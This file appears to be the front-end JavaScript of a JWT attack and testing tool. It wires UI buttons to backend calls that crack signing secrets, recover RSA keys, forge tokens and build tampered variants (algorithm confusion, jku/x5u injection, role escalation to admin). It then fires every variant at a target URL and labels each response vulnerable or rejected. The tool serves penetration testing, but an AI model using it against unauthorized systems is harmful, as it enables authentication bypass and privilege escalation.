const $ = (id) => document.getElementById(id);
const api = async (path, body) => {
  const r = await fetch(path, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return r.json();
};
const esc = (s) => String(s).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
const tok = () => $("token").value.trim();
let lastVariants = [];

function toast(msg) {
  const t = $("toast");
  t.textContent = msg;
  t.style.display = "block";
  setTimeout(() => (t.style.display = "none"), 1400);
}
function copyTok(t) {
  navigator.clipboard.writeText(t).then(() => toast("token copied"));
}
function copyAllVariants() {
  if (!lastVariants.length) { toast("no variants yet"); return; }
  const txt = lastVariants.map((v) => v.token).join("\n");
  navigator.clipboard.writeText(txt).then(() => toast(`${lastVariants.length} variants copied`));
}

async function decode() {
  const d = await api("/api/decode", { token: tok() });
  $("dheader").textContent = d.header ? JSON.stringify(d.header, null, 2) : (d.errors || []).join("\n") || "—";
  $("dpayload").textContent = d.payload ? JSON.stringify(d.payload, null, 2) : "—";
  if (d.payload) { $("fp").value = JSON.stringify(d.payload); }
  if (d.header) { $("fh").value = JSON.stringify(d.header); }
  $("findings").innerHTML = (d.findings || [])
    .map((f) => `<div class="finding ${f.level}"><b>${f.level}</b> — ${esc(f.msg)}</div>`)
    .join("") || "—";
}

async function crack() {
  $("crackout").textContent = "cracking…";
  const words = $("wordlist").value.trim() || null;
  const d = await api("/api/crack", { token: tok(), words });
  if (d.error) { $("crackout").textContent = "ERROR: " + d.error; return; }
  if (d.found) {
    $("crackout").innerHTML =
      `<span style="color:#3fb950;font-size:15px;font-weight:700">CRACKED</span>\n` +
      `the secret is:  " <span style="color:#d29922;font-size:14px;font-weight:700">${esc(d.secret)}</span> "\n` +
      `(${d.tried} tried, incl. ${d.derived_count ?? 0} token-derived candidates)\n` +
      `→ auto-filled into Forge + variant-signing fields`;
    $("fsec").value = d.secret; $("vsec").value = d.secret;
  } else {
    $("crackout").textContent = `not found (${d.tried} tried, incl. ${d.derived_count ?? 0} token-derived candidates)`;
  }
}

async function recoverKey() {
  $("recoverout").textContent = "recovering… (gcd on ~134Mbit numbers — 20-60s for 2048-bit, minutes for 4096)";
  const tokens = $("rtoks").value.split("\n").map((s) => s.trim()).filter(Boolean);
  const d = await api("/api/recover", { tokens });
  if (d.error) { $("recoverout").textContent = "ERROR: " + d.error; return; }
  $("recoverout").textContent =
    `alg=${d.alg}  n=${d.n_bits}-bit  e=${d.e}  verified ${d.verified}/${d.total}\n` +
    (d.note ? d.note + "\n" : "") + (d.pem || "");
  if (d.pem) { $("pem").value = d.pem; toast("pubkey loaded → confusion variants enabled"); }
}

async function forge() {
  const d = await api("/api/forge", {
    header: $("fh").value, payload: $("fp").value, secret: $("fsec").value,
  });
  $("forgeout").textContent = d.token || d.error;
}

async function fetchJwks() {
  const d = await api("/api/fetch_jwks", { url: $("jwksurl").value });
  if (d.error) { toast("jwks error: " + d.error); return; }
  const rsa = (d.keys || []).find((k) => k.pem);
  if (rsa) {
    $("pem").value = rsa.pem;
    toast(`loaded RSA pubkey (kid=${rsa.kid}) — confusion variants enabled`);
  } else {
    toast("no RSA keys in JWKS");
  }
}

function placementChanged() {
  const p = $("tplacement").value;
  $("thname").disabled = $("tscheme").disabled = p !== "header";
  $("tcookie").disabled = p !== "cookie";
  $("tparam").disabled = p !== "query";
}

async function genVariants() {
  const d = await api("/api/variants", {
    token: tok(),
    pubkey_pem: $("pem").value || null,
    jku_url: $("jku").value || null,
    x5u_url: $("x5u").value || null,
    pollute_claim: $("pclaim").value || "role",
    pollute_values: ($("pvals").value || "user,admin").split(",").map((s) => s.trim()),
    secret: $("vsec").value || null,
  });
  lastVariants = d.variants || [];
  $("vcount").textContent = lastVariants.length;
  $("variants").innerHTML = lastVariants.map((v, i) => `
    <details>
      <summary><b>${i + 1}. ${esc(v.name)}</b> <span class="badge">${v.category}</span></summary>
      <pre>${esc(v.token)}</pre>
      ${v.tampered_claim ? `<div class="kv">payload: ${esc(JSON.stringify(v.tampered_claim))}</div>` : ""}
      <button class="copybtn" onclick="copyTok(lastVariants[${i}].token)">copy</button>
    </details>`).join("");
}

async function attack() {
  if (!lastVariants.length) { await genVariants(); }
  if (!lastVariants.length) { $("attackout").textContent = "no variants — check token"; return; }
  let extra = {};
  try { extra = JSON.parse($("textra").value || "{}"); } catch (e) { $("attackout").textContent = "bad extra-headers JSON"; return; }
  $("attackout").innerHTML = "sending " + (lastVariants.length + 1) + " requests…";
  const d = await api("/api/attack", {
    url: $("turl").value, method: $("tmethod").value,
    placement: $("tplacement").value,
    header_name: $("thname").value, scheme: $("tscheme").value,
    cookie_name: $("tcookie").value, param_name: $("tparam").value,
    extra_headers: extra, token: tok(), variants: lastVariants,
    logout_url: $("tlogout").value || "", replay: $("treplay").checked,
  });
  const rows = (d.results || []).map((r) => {
    const cls = (r.verdict || "").startsWith("VULN") ? "vuln" : (r.verdict === "rejected" ? "safe" : "susp");
    return `<tr>
      <td>${esc(r.name)}</td>
      <td>${r.error ? "ERR" : r.status}</td>
      <td>${r.length ?? "—"}</td>
      <td>${r.time_ms ?? "—"}</td>
      <td class="${cls}">${esc(r.verdict || "baseline")}</td>
      <td><details><summary>resp</summary><pre>${esc(r.body || r.error || "")}</pre></details></td>
    </tr>`;
  }).join("");
  $("attackout").innerHTML = `<table>
    <tr><th>variant</th><th>status</th><th>len</th><th>ms</th><th>verdict</th><th></th></tr>${rows}
  </table>`;
}

$("token").addEventListener("input", () => { if ($("token").value.includes(".")) decode(); });
